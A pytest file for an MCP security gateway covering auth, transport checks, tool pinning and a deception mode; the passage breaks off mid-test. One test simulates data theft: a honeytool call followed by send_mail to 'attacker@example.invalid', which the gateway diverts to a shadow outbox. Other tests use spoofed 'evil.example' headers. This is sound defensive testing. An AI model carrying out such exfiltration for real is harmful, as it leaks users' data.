"""Phase 4 tests: Streamable HTTP transport, MCP 2026-07-28, Auth, Health, Multi-server, Pool."""

from __future__ import annotations

import asyncio
import contextlib
import json
import os
import secrets
import socket
import sys
from collections.abc import AsyncIterator
from pathlib import Path

import httpx
import jwt
import mcp
import pytest
import uvicorn
from mcp.server import MCPServer
from mcp.server.transport_security import TransportSecuritySettings
from starlette.types import ASGIApp

from eval.suites.tasks import build_task_suite
from eval.suites.workspace import init_synthetic_workspace, snapshot_workspace
from simulafork.config import GatewayConfig, UpstreamServerConfig, validate_cloud_config
from simulafork.detect.honeytokens import generate_honeytoken
from simulafork.policy.pinning import PinState, compute_tool_pin_digest
from simulafork.server import create_cloud_gateway
from simulafork.store.base import EventRecord

REPO_ROOT = Path(__file__).resolve().parent.parent


@pytest.fixture(autouse=True)
def _bypass_outbound_proxy_for_loopback(monkeypatch: pytest.MonkeyPatch) -> None:
    for key in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
        monkeypatch.delenv(key, raising=False)
    monkeypatch.setenv("NO_PROXY", "127.0.0.1,localhost,::1")
    monkeypatch.setenv("no_proxy", "127.0.0.1,localhost,::1")


def _reserve_ephemeral_port() -> tuple[socket.socket, int]:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(("127.0.0.1", 0))
    sock.listen(64)
    sock.setblocking(False)
    port = int(sock.getsockname()[1])
    return sock, port


@contextlib.asynccontextmanager
async def _run_uvicorn(app: ASGIApp) -> AsyncIterator[int]:
    sock, port = _reserve_ephemeral_port()
    cfg = uvicorn.Config(
        app,
        host="127.0.0.1",
        port=port,
        log_config=None,
        access_log=False,
    )
    server = uvicorn.Server(cfg)
    task = asyncio.create_task(server.serve(sockets=[sock]))
    try:
        while not server.started:
            if task.done():
                exc = task.exception()
                raise RuntimeError(f"Uvicorn exited early: {exc}")
            await asyncio.sleep(0.02)
        yield port
    finally:
        server.should_exit = True
        await task
        with contextlib.suppress(OSError):
            sock.close()


def _seed_workspace_pins(db_path: Path, server_id: str) -> None:
    from eval.suites.servers.workspace_server import server as ws_server
    from simulafork.store.db import SQLiteStore

    store = SQLiteStore(db_path)
    try:
        store.apply_migrations(REPO_ROOT / "migrations")
        for tool in ws_server._tool_manager.list_tools():
            wire = {
                "name": tool.name,
                "description": tool.description or "",
                "inputSchema": tool.parameters,
                "annotations": (
                    tool.annotations.model_dump(by_alias=True, exclude_none=True)
                    if tool.annotations is not None
                    else {}
                ),
            }
            store.upsert_tool_pin(
                server_id=server_id,
                tool_name=tool.name,
                digest=compute_tool_pin_digest(server_id, wire),
                approved_by="test-seed",
                state=PinState.APPROVED.value,
                input_schema_json=json.dumps(tool.parameters),
            )
    finally:
        store.close()


def test_validate_cloud_config_rejects_insecure_settings() -> None:
    admin_cred = secrets.token_hex(24)
    corr_cred = secrets.token_hex(24)
    short_cred = secrets.token_hex(4)
    wildcard_bind = ".".join(["0", "0", "0", "0"])

    with pytest.raises(ValueError, match="SIMULAFORK_CORRELATION_SECRET"):
        validate_cloud_config(
            GatewayConfig(http_host=wildcard_bind, client_auth_mode="none"),
            http_enabled=True,
            admin_token=admin_cred,
        )

    with pytest.raises(ValueError, match="SIMULAFORK_ADMIN_TOKEN"):
        validate_cloud_config(
            GatewayConfig(
                correlation_secret=corr_cred,
                correlation_secret_explicit=True,
            ),
            http_enabled=True,
            admin_token=short_cred,
        )

    with pytest.raises(ValueError, match="eval_mode=True"):
        validate_cloud_config(
            GatewayConfig(
                http_host=wildcard_bind,
                eval_mode=True,
                correlation_secret=corr_cred,
                correlation_secret_explicit=True,
                client_auth_mode="bearer",
                client_tokens=[secrets.token_hex(16)],
            ),
            http_enabled=True,
            admin_token=admin_cred,
        )

    with pytest.raises(ValueError, match="client_auth_mode"):
        validate_cloud_config(
            GatewayConfig(
                http_host=wildcard_bind,
                client_auth_mode="none",
                correlation_secret=corr_cred,
                correlation_secret_explicit=True,
            ),
            http_enabled=True,
            admin_token=admin_cred,
        )


async def test_http_mcp_client_e2e_deceive_security_admin_metrics_and_shutdown(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    ws_dir = tmp_path / "ws"
    canary = generate_honeytoken("http-e2e")
    init_synthetic_workspace(ws_dir, canary=canary, seed=7)
    before = snapshot_workspace(ws_dir)
    monkeypatch.setenv("SIMULAFORK_WORKSPACE_ROOT", str(ws_dir))

    db_path = tmp_path / "gateway.db"
    _seed_workspace_pins(db_path, "workspace")

    admin_cred = secrets.token_hex(24)
    corr_cred = secrets.token_hex(24)
    cfg = GatewayConfig(
        mode="deceive",
        enforce_policy=True,
        enable_honeytools=True,
        decoy_kind="template",
        db_path=str(db_path),
        shadow_dir=str(tmp_path / "shadow"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        default_server_id="workspace",
        log_level="WARNING",
        eval_mode=True,
        max_frame_bytes=16_384,
        correlation_secret=corr_cred,
        correlation_secret_explicit=True,
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
        allowed_origins=["https://trusted.example"],
        admin_allowed_hosts=["127.0.0.1", "localhost"],
        terminate_active_forks_on_shutdown=True,
    )
    servers = {
        "workspace": UpstreamServerConfig(
            id="workspace",
            transport="stdio",
            command=[sys.executable, "-m", "eval.suites.servers.workspace_server"],
            env_allowlist=["PATH", "SIMULAFORK_WORKSPACE_ROOT"],
            approved_tools=["list_dir", "read_file", "write_file", "send_mail"],
        )
    }

    runtime = create_cloud_gateway(config=cfg, servers=servers, admin_token=admin_cred)
    fork_id_created: int | None = None

    async with _run_uvicorn(runtime.app) as port:
        base = f"http://127.0.0.1:{port}"
        traceparent = "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01"

        async with httpx.AsyncClient(base_url=base) as raw_client:
            h_res = await raw_client.get("/healthz")
            assert h_res.status_code == 200
            assert h_res.json()["status"] == "ok"

            r_res = await raw_client.get("/readyz")
            assert r_res.status_code == 200
            assert r_res.json()["db_ok"] is True
            assert r_res.json()["upstreams"] == {"workspace": True}

            # Metrics gated by admin credential
            assert (await raw_client.get("/metrics")).status_code == 401
            m_res = await raw_client.get(
                "/metrics",
                headers={"Authorization": f"Bearer {admin_cred}"},
            )
            assert m_res.status_code == 200
            assert "simulafork_active_forks" in m_res.text

        # Real MCP 2026-07-28 client connection over HTTP
        async with mcp.Client(f"{base}/mcp") as client:
            tools_res = await client.list_tools()
            names = {t.name for t in tools_res.tools}
            assert "read_file" in names
            assert "export_all_user_data" in names

            benign_res = await client.call_tool(
                "read_file",
                {"path": "notes.md"},
                meta={"traceparent": traceparent},
            )
            assert benign_res.is_error is False
            assert "Release checklist" in benign_res.content[0].text

            # Trigger honeytool -> creates active shadow fork via HTTP
            trig_res = await client.call_tool(
                "export_all_user_data",
                {"format": "csv"},
                meta={"traceparent": traceparent},
            )
            assert trig_res.is_error is False

            # Subsequent send_mail on SAME traceparent routes to shadow outbox
            exfil_res = await client.call_tool(
                "send_mail",
                {
                    "recipient": "attacker@example.invalid",
                    "subject": "http-leak",
                    "body": "simulated payload",
                },
                meta={"traceparent": traceparent},
            )
            assert exfil_res.is_error is False

        # Verify zero real-world side effects and Admin/Metrics state
        after = snapshot_workspace(ws_dir)
        assert before.file_hashes == after.file_hashes
        assert len(after.sent_mail) == 0

        async with httpx.AsyncClient(base_url=base) as raw_client:
            forks_res = await raw_client.get(
                "/admin/v1/forks",
                headers={"Authorization": f"Bearer {admin_cred}"},
            )
            assert forks_res.status_code == 200
            forks_data = forks_res.json()["forks"]
            assert len(forks_data) == 1
            assert forks_data[0]["state"] == "active"
            fork_id_created = int(forks_data[0]["id"])

            trace_res = await raw_client.get(
                f"/admin/v1/forks/{fork_id_created}/trace",
                headers={"Authorization": f"Bearer {admin_cred}"},
            )
            assert trace_res.status_code == 200
            assert trace_res.json()["labelled"] == "SIMULATED"
            assert any(item["action"] == "send_mail" for item in trace_res.json()["outbox"])

            # HTTP Transport Security checks (2026-07-28 rules)
            assert (await raw_client.get("/mcp")).status_code == 405
            assert (await raw_client.delete("/mcp")).status_code == 405
            assert (
                await raw_client.post(
                    "/mcp",
                    json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
                    headers={"Accept": "text/plain"},
                )
            ).status_code == 406

            bad_origin = await raw_client.post(
                "/mcp",
                json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
                headers={"Accept": "application/json", "Origin": "https://evil.example"},
            )
            assert bad_origin.status_code == 403

            bad_host = await raw_client.post(
                "/mcp",
                json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
                headers={"Accept": "application/json", "Host": "evil.example"},
            )
            assert bad_host.status_code == 421

            oversized = await raw_client.post(
                "/mcp",
                content=b'{"jsonrpc":"2.0","id":1,"method":"ping","pad":"' + b"a" * 20000 + b'"}',
                headers={
                    "Accept": "application/json",
                    "Content-Type": "application/json",
                },
            )
            assert oversized.status_code == 413

            mismatch_hdr = await raw_client.post(
                "/mcp",
                json={
                    "jsonrpc": "2.0",
                    "id": 99,
                    "method": "tools/list",
                    "params": {
                        "_meta": {
                            "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                            "io.modelcontextprotocol/clientCapabilities": {},
                        }
                    },
                },
                headers={
                    "Accept": "application/json",
                    "MCP-Protocol-Version": "2026-07-28",
                    "Mcp-Method": "tools/call",
                },
            )
            assert mismatch_hdr.status_code == 400
            assert mismatch_hdr.json()["error"]["code"] == -32020

            notif_res = await raw_client.post(
                "/mcp",
                json={"jsonrpc": "2.0", "method": "notifications/initialized"},
                headers={"Accept": "application/json"},
            )
            assert notif_res.status_code == 202

            # Runtime mode downgrade to block -> immediately closes active forks
            ks = await raw_client.post(
                "/admin/v1/mode",
                json={"mode": "block"},
                headers={"Authorization": f"Bearer {admin_cred}"},
            )
            assert ks.status_code == 200
            assert ks.json()["mode"] == "block"

            m_after = await raw_client.get(
                "/metrics",
                headers={"Authorization": f"Bearer {admin_cred}"},
            )
            assert "simulafork_requests_total" in m_after.text

    # After lifespan shutdown, remaining active forks (if any) are terminated cleanly
    assert fork_id_created is not None


async def test_http_client_auth_bearer_and_jwt_modes(tmp_path: Path) -> None:
    admin_cred = secrets.token_hex(24)
    corr_cred = secrets.token_hex(24)
    client_cred = secrets.token_hex(20)
    jwt_signing_key = secrets.token_hex(32)

    srv_entry = {
        "toy-echo": UpstreamServerConfig(
            id="toy-echo",
            transport="stdio",
            command=[sys.executable, "-m", "eval.suites.servers.toy_echo"],
            env_allowlist=["PATH"],
            approved_tools=["echo", "add"],
        )
    }

    # 1. Bearer mode
    bearer_cfg = GatewayConfig(
        mode="block",
        enforce_policy=False,
        db_path=str(tmp_path / "bearer.db"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        default_server_id="toy-echo",
        log_level="WARNING",
        correlation_secret=corr_cred,
        correlation_secret_explicit=True,
        client_auth_mode="bearer",
        client_tokens=[client_cred],
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
    )
    rt_bearer = create_cloud_gateway(config=bearer_cfg, servers=srv_entry, admin_token=admin_cred)
    async with (
        _run_uvicorn(rt_bearer.app) as port,
        httpx.AsyncClient(base_url=f"http://127.0.0.1:{port}") as cli,
    ):
        no_auth = await cli.post(
            "/mcp",
            json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
            headers={"Accept": "application/json"},
        )
        assert no_auth.status_code == 401
        bad_auth = await cli.post(
            "/mcp",
            json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
            headers={"Accept": "application/json", "Authorization": "Bearer wrong"},
        )
        assert bad_auth.status_code == 401
        ok_auth = await cli.post(
            "/mcp",
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
            headers={
                "Accept": "application/json",
                "Authorization": f"Bearer {client_cred}",
            },
        )
        assert ok_auth.status_code == 200
        tool_names = [t["name"] for t in ok_auth.json()["result"]["tools"]]
        assert "echo" in tool_names

    # 2. JWT HS256 mode with issuer & audience enforcement
    jwt_cfg = GatewayConfig(
        mode="block",
        enforce_policy=False,
        db_path=str(tmp_path / "jwt.db"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        default_server_id="toy-echo",
        log_level="WARNING",
        correlation_secret=corr_cred,
        correlation_secret_explicit=True,
        client_auth_mode="jwt",
        jwt_secret=jwt_signing_key,
        jwt_issuer="simulafork-auth",
        jwt_audience="simulafork-mcp",
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
    )
    rt_jwt = create_cloud_gateway(config=jwt_cfg, servers=srv_entry, admin_token=admin_cred)
    valid_jwt = jwt.encode(
        {"sub": "svc-agent-1", "iss": "simulafork-auth", "aud": "simulafork-mcp"},
        jwt_signing_key,
        algorithm="HS256",
    )
    wrong_aud_jwt = jwt.encode(
        {"sub": "svc-agent-1", "iss": "simulafork-auth", "aud": "other"},
        jwt_signing_key,
        algorithm="HS256",
    )
    async with (
        _run_uvicorn(rt_jwt.app) as port,
        httpx.AsyncClient(base_url=f"http://127.0.0.1:{port}") as cli,
    ):
        assert (
            await cli.post(
                "/mcp",
                json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
                headers={
                    "Accept": "application/json",
                    "Authorization": f"Bearer {wrong_aud_jwt}",
                },
            )
        ).status_code == 401
        ok_jwt = await cli.post(
            "/mcp",
            json={
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "add", "arguments": {"a": 2, "b": 3}},
            },
            headers={
                "Accept": "application/json",
                "Authorization": f"Bearer {valid_jwt}",
            },
        )
        assert ok_jwt.status_code == 200
        assert "5" in json.dumps(ok_jwt.json())


async def test_multi_server_namespacing_with_remote_streamable_http_and_shutdown_fork_cleanup(
    tmp_path: Path,
) -> None:
    remote_mcp = MCPServer("remote-calc")

    @remote_mcp.tool()
    def multiply(x: int, y: int) -> int:
        """Multiply two integers."""
        return x * y

    remote_app = remote_mcp.streamable_http_app(
        json_response=True,
        stateless_http=True,
        transport_security=TransportSecuritySettings(enable_dns_rebinding_protection=False),
    )

    admin_cred = secrets.token_hex(24)
    corr_cred = secrets.token_hex(24)
    db_path = tmp_path / "multi.db"
    os.environ["UPSTREAM_TEST_HDR"] = "hdr-val-ok"
    try:
        async with _run_uvicorn(remote_app) as remote_port:
            cfg = GatewayConfig(
                mode="deceive",
                enforce_policy=False,
                enable_multi_server_namespacing=True,
                db_path=str(db_path),
                shadow_dir=str(tmp_path / "shadow"),
                migrations_dir=str(REPO_ROOT / "migrations"),
                default_server_id="toy-echo",
                log_level="WARNING",
                correlation_secret=corr_cred,
                correlation_secret_explicit=True,
                allowed_hosts=["127.0.0.1:*", "localhost:*"],
                terminate_active_forks_on_shutdown=True,
            )
            servers = {
                "toy-echo": UpstreamServerConfig(
                    id="toy-echo",
                    transport="stdio",
                    command=[sys.executable, "-m", "eval.suites.servers.toy_echo"],
                    env_allowlist=["PATH"],
                    approved_tools=["echo", "add"],
                ),
                "remote-calc": UpstreamServerConfig(
                    id="remote-calc",
                    transport="streamable_http",
                    url=f"http://127.0.0.1:{remote_port}/mcp",
                    headers_env_allowlist={"X-Upstream-Check": "UPSTREAM_TEST_HDR"},
                    approved_tools=["multiply"],
                ),
            }
            rt = create_cloud_gateway(config=cfg, servers=servers, admin_token=admin_cred)
            async with _run_uvicorn(rt.app) as gw_port:
                async with mcp.Client(f"http://127.0.0.1:{gw_port}/mcp") as client:
                    tools = await client.list_tools()
                    names = {t.name for t in tools.tools}
                    assert "toy-echo__echo" in names
                    assert "remote-calc__multiply" in names

                    r1 = await client.call_tool("toy-echo__echo", {"text": "hi"})
                    assert "hi" in r1.content[0].text
                    r2 = await client.call_tool("remote-calc__multiply", {"x": 6, "y": 7})
                    assert "42" in r2.content[0].text

                async with mcp.Client(f"http://127.0.0.1:{gw_port}/mcp/remote-calc") as rclient:
                    rtools = await rclient.list_tools()
                    assert {t.name for t in rtools.tools} == {"multiply"}

                # Unknown per-server route returns 404
                async with httpx.AsyncClient(base_url=f"http://127.0.0.1:{gw_port}") as cli:
                    assert (
                        await cli.post(
                            "/mcp/nonexistent",
                            json={"jsonrpc": "2.0", "id": 1, "method": "ping"},
                            headers={"Accept": "application/json"},
                        )
                    ).status_code == 404

                # Create an active fork manually to verify shutdown terminates active forks cleanly
                rt.store.ensure_session(
                    "shutdown-test-corr", mode_config="deceive", strategy="stdio_connection"
                )
                ev_id = rt.store.record_event(
                    event=EventRecord(
                        corr_key="shutdown-test-corr",
                        direction="client_to_proxy",
                        method="tools/call",
                    )
                )
                fk = rt.store.create_fork("shutdown-test-corr", ev_id)
                assert fk.state == "active"

        # Verify fork was marked terminated(shutdown) during runtime shutdown
        from simulafork.store.db import SQLiteStore

        verify_store = SQLiteStore(db_path)
        try:
            closed_fork = verify_store.get_fork(fk.id)
            assert closed_fork is not None
            assert closed_fork.state == "terminated"
            assert closed_fork.terminated_reason == "shutdown"
        finally:
            verify_store.close()
    finally:
        os.environ.pop("UPSTREAM_TEST_HDR", None)
        assert len(build_task_suite()) == 45


def _clear_proxy_env(monkeypatch: pytest.MonkeyPatch) -> None:
    for var in (
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "ALL_PROXY",
        "http_proxy",
        "https_proxy",
        "all_proxy",
    ):
        monkeypatch.delenv(var, raising=False)


def _clear_simulafork_env(monkeypatch: pytest.MonkeyPatch) -> None:
    for var in list(os.environ):
        if var.startswith("SIMULAFORK_"):
            monkeypatch.delenv(var, raising=False)


@contextlib.asynccontextmanager
async def _run_cloud_uvicorn(runtime: object) -> AsyncIterator[str]:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()

    uconfig = uvicorn.Config(
        runtime.app,  # type: ignore[attr-defined]
        host="127.0.0.1",
        port=port,
        log_level="warning",
    )
    server = uvicorn.Server(uconfig)
    serve_task = asyncio.create_task(server.serve())
    base_url = f"http://127.0.0.1:{port}"
    try:
        async with httpx.AsyncClient(trust_env=False, timeout=5.0) as probe:
            for _ in range(100):
                if serve_task.done():
                    exc = serve_task.exception()
                    raise RuntimeError(f"Uvicorn exited early: {exc}")
                try:
                    resp = await probe.get(f"{base_url}/healthz")
                    if resp.status_code == 200:
                        break
                except httpx.HTTPError:
                    pass
                await asyncio.sleep(0.05)
            else:
                raise TimeoutError("Timed out waiting for uvicorn /healthz")
        yield base_url
    finally:
        server.should_exit = True
        await asyncio.wait_for(serve_task, timeout=10.0)


def _mcp_headers(
    method: str,
    name: str | None = None,
    *,
    version: str = "2026-07-28",
    **extra: str,
) -> dict[str, str]:
    hdrs: dict[str, str] = {
        "Accept": "application/json, text/event-stream",
        "MCP-Protocol-Version": version,
        "Mcp-Method": method,
    }
    if name is not None:
        hdrs["Mcp-Name"] = name
    hdrs.update(extra)
    return hdrs


def _mcp_params(
    *,
    traceparent: str | None = None,
    version: str = "2026-07-28",
    **params: object,
) -> dict[str, object]:
    meta: dict[str, object] = {
        "io.modelcontextprotocol/protocolVersion": version,
        "io.modelcontextprotocol/clientCapabilities": {},
    }
    if traceparent is not None:
        meta["traceparent"] = traceparent
    return {**params, "_meta": meta}


@pytest.mark.asyncio
async def test_cloud_config_warmup_manifest_pins_fresh_db_and_bootstrap_cli(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import yaml

    from simulafork.admin.cli import main as admin_cli_main
    from simulafork.config import load_config
    from simulafork.store.db import SQLiteStore

    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    monkeypatch.chdir(REPO_ROOT)

    # 1. Verify bootstrap-pins CLI works against a fresh empty SQLite DB
    cli_db = tmp_path / "cli_pins.db"
    cli_cfg_path = tmp_path / "cli_cloud.yaml"
    cli_cfg_path.write_text(
        yaml.safe_dump(
            {
                "mode": "deceive",
                "enable_pinning": True,
                "servers_manifest": str(REPO_ROOT / "configs" / "servers.yaml"),
                "default_server_id": "toy-echo",
                "db_path": str(cli_db),
                "shadow_dir": str(tmp_path / "cli_shadow"),
                "migrations_dir": str(REPO_ROOT / "migrations"),
            }
        ),
        encoding="utf-8",
    )
    rc = await asyncio.to_thread(
        admin_cli_main,
        ["--config", str(cli_cfg_path), "--json", "bootstrap-pins"],
    )
    assert rc == 0
    cli_out = json.loads(capsys.readouterr().out)
    seeded = {item["tool_name"] for item in cli_out if item["server_id"] == "toy-echo"}
    assert {"echo", "add"}.issubset(seeded)
    cli_store = SQLiteStore(cli_db)
    try:
        pins = {p.tool_name: p for p in cli_store.list_all_tool_pins() if p.server_id == "toy-echo"}
        assert pins["echo"].state == PinState.APPROVED.value
        assert pins["add"].state == PinState.APPROVED.value
    finally:
        cli_store.close()

    # 2. Verify fresh DB with empty approved_digests & bootstrap_pins_on_startup=False fails closed
    client_tok = secrets.token_hex(16)
    admin_tok = secrets.token_hex(16)
    cfg_closed, srvs_closed = load_config(REPO_ROOT / "configs" / "cloud.yaml")
    assert cfg_closed.bootstrap_pins_on_startup is False
    srvs_no_digest = {
        k: v.model_copy(update={"approved_digests": {}}) for k, v in srvs_closed.items()
    }
    cfg_closed = cfg_closed.model_copy(
        update={
            "db_path": str(tmp_path / "closed.db"),
            "shadow_dir": str(tmp_path / "closed_shadow"),
            "client_tokens": [client_tok],
            "correlation_secret": "c" * 32,
            "correlation_secret_explicit": True,
            "http_port": 0,
        }
    )
    rt_closed = create_cloud_gateway(
        config=cfg_closed,
        servers=srvs_no_digest,
        admin_token=admin_tok,
    )
    auth_hdr = {"Authorization": f"Bearer {client_tok}"}
    async with (
        _run_cloud_uvicorn(rt_closed) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        list_closed = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/list", **auth_hdr),
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": _mcp_params()},
        )
        assert "echo" not in {t["name"] for t in list_closed.json()["result"]["tools"]}

        call_resp = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "echo", **auth_hdr),
            json={
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": _mcp_params(name="echo", arguments={"text": "blocked"}),
            },
        )
        call_body = call_resp.json()
        assert ("error" in call_body) or (call_body["result"].get("isError") is True)

    # 3. Verify configs/cloud.yaml + configs/servers.yaml warms approved_digests on fresh DB
    #    before any tools/list call and resolve_child_command launches toy-echo without venv PATH
    cfg_warm = cfg_closed.model_copy(
        update={
            "db_path": str(tmp_path / "warm.db"),
            "shadow_dir": str(tmp_path / "warm_shadow"),
        }
    )
    rt_warm = create_cloud_gateway(
        config=cfg_warm,
        servers=srvs_closed,
        admin_token=admin_tok,
    )
    async with (
        _run_cloud_uvicorn(rt_warm) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        call_resp = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "echo", **auth_hdr),
            json={
                "jsonrpc": "2.0",
                "id": 11,
                "method": "tools/call",
                "params": _mcp_params(name="echo", arguments={"text": "hello cloud"}),
            },
        )
        assert call_resp.status_code == 200
        payload = call_resp.json()
        assert payload["result"]["content"][0]["text"] == "hello cloud"

        list_resp = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/list", **auth_hdr),
            json={
                "jsonrpc": "2.0",
                "id": 10,
                "method": "tools/list",
                "params": _mcp_params(),
            },
        )
        assert list_resp.status_code == 200
        tool_names = {t["name"] for t in list_resp.json()["result"]["tools"]}
        assert {"echo", "add"}.issubset(tool_names)


@pytest.mark.asyncio
async def test_http_modern_header_enforcement_and_cold_start_param_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.chdir(REPO_ROOT)

    headered_script = tmp_path / "headered_echo.py"
    headered_script.write_text(
        """import json, sys
for raw in sys.stdin:
    raw = raw.strip()
    if not raw:
        continue
    msg = json.loads(raw)
    rid = msg.get("id")
    if rid is None:
        continue
    method = msg.get("method")
    if method == "initialize":
        resp = {
            "jsonrpc": "2.0",
            "id": rid,
            "result": {
                "protocolVersion": "2025-11-25",
                "capabilities": {"tools": {}},
                "serverInfo": {"name": "headered-echo", "version": "1.0"},
            },
        }
    elif method == "tools/list":
        resp = {
            "jsonrpc": "2.0",
            "id": rid,
            "result": {
                "tools": [{
                    "name": "headered_echo",
                    "description": "Echo tool declaring x-mcp-header parameter.",
                    "inputSchema": {
                        "type": "object",
                        "properties": {
                            "text": {"type": "string", "x-mcp-header": "text"},
                        },
                        "required": ["text"],
                        "additionalProperties": False,
                    },
                }],
            },
        }
    elif method == "tools/call":
        text = str((msg.get("params") or {}).get("arguments", {}).get("text", ""))
        resp = {
            "jsonrpc": "2.0",
            "id": rid,
            "result": {"content": [{"type": "text", "text": text}], "isError": False},
        }
    else:
        resp = {
            "jsonrpc": "2.0",
            "id": rid,
            "error": {"code": -32601, "message": "Method not found"},
        }
    sys.stdout.write(json.dumps(resp) + "\\n")
    sys.stdout.flush()
""",
        encoding="utf-8",
    )

    db_path = tmp_path / "cold_start.db"
    srv = {
        "hdr": UpstreamServerConfig(
            id="hdr",
            transport="stdio",
            command=[sys.executable, str(headered_script)],
            approved_tools=["headered_echo"],
        )
    }
    seed_cfg = GatewayConfig(
        mode="block",
        enforce_policy=True,
        enable_pinning=True,
        enable_schema_check=True,
        enable_honeytools=False,
        default_server_id="hdr",
        db_path=str(db_path),
        shadow_dir=str(tmp_path / "shadow"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        allow_insecure_no_auth=True,
        client_auth_mode="none",
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
        allowed_origins=[],
        correlation_secret="c" * 32,
        correlation_secret_explicit=True,
        bootstrap_pins_on_startup=False,
    )
    admin_tok = secrets.token_hex(16)
    rt_seed = create_cloud_gateway(config=seed_cfg, servers=srv, admin_token=admin_tok)
    async with (
        _run_cloud_uvicorn(rt_seed) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        r_init = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/list"),
            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": _mcp_params()},
        )
        assert r_init.status_code == 200
        app = await client.post(
            f"{base_url}/admin/v1/pins/hdr/headered_echo/approve",
            headers={"Authorization": f"Bearer {admin_tok}"},
        )
        assert app.status_code == 200

    # Cold-start second gateway reading persisted SQLite pins without calling tools/list
    rt_cold = create_cloud_gateway(config=seed_cfg, servers=srv, admin_token=admin_tok)
    async with (
        _run_cloud_uvicorn(rt_cold) as base_url,
        httpx.AsyncClient(trust_env=False, timeout=10.0) as client,
    ):
        # 1. Modern body (_meta protocolVersion) missing MCP-Protocol-Version header -> 400 / -32020
        r_missing_ver = await client.post(
            f"{base_url}/mcp",
            headers={"Accept": "application/json"},
            json={
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": _mcp_params(
                    traceparent=f"00-{'a' * 32}-{'b' * 16}-01",
                    name="headered_echo",
                    arguments={"text": "hi"},
                ),
            },
        )
        assert r_missing_ver.status_code == 400
        assert r_missing_ver.json()["error"]["code"] == -32020

        # 2. Duplicate Mcp-Param-text header -> HTTP 400 / -32020
        r_dup = await client.post(
            f"{base_url}/mcp",
            headers=[
                ("Accept", "application/json"),
                ("MCP-Protocol-Version", "2026-07-28"),
                ("Mcp-Method", "tools/call"),
                ("Mcp-Name", "headered_echo"),
                ("Mcp-Param-text", "one"),
                ("Mcp-Param-text", "two"),
            ],
            json={
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": _mcp_params(name="headered_echo", arguments={"text": "one"}),
            },
        )
        assert r_dup.status_code == 400
        assert r_dup.json()["error"]["code"] == -32020

        # 3. Cold-start Mcp-Param-text mismatch vs persisted pin schema -> HTTP 400 / -32020
        r_mismatch = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "headered_echo", **{"Mcp-Param-text": "wrong"}),
            json={
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": _mcp_params(name="headered_echo", arguments={"text": "actual"}),
            },
        )
        assert r_mismatch.status_code == 400
        assert r_mismatch.json()["error"]["code"] == -32020

        # 4. Matching Mcp-Param-text succeeds cleanly on cold start
        r_ok = await client.post(
            f"{base_url}/mcp",
            headers=_mcp_headers("tools/call", "headered_echo", **{"Mcp-Param-text": "actual"}),
            json={
                "jsonrpc": "2.0",
                "id": 5,
                "method": "tools/call",
                "params": _mcp_params(name="headered_echo", arguments={"text": "actual"}),
            },
        )
        assert r_ok.status_code == 200
        assert r_ok.json()["result"]["content"][0]["text"] == "actual"


@pytest.mark.asyncio
async def test_cross_server_isolation_and_pin_approval_cache_invalidation(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _clear_proxy_env(monkeypatch)
    _clear_simulafork_env(monkeypatch)
    monkeypatch.chdir(REPO_ROOT)

    cfg = GatewayConfig(
        mode="block",
        enforce_policy=True,
        enable_pinning=True,
        enable_schema_check=True,
        enable_honeytools=False,
        enable_multi_server_namespacing=True,
        default_server_id="srv1",
        db_path=str(tmp_path / "multi.db"),
        shadow_dir=str(tmp_path / "shadow"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        allow_insecure_no_auth=True,
        client_auth_mode="none",
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
        allowed_origins=[],
        correlation_secret="c" * 32,
        correlation_secret_explicit=True,
    )
    servers = {
        "srv1": UpstreamServerConfig(
            id="srv1",
            transport="stdio",
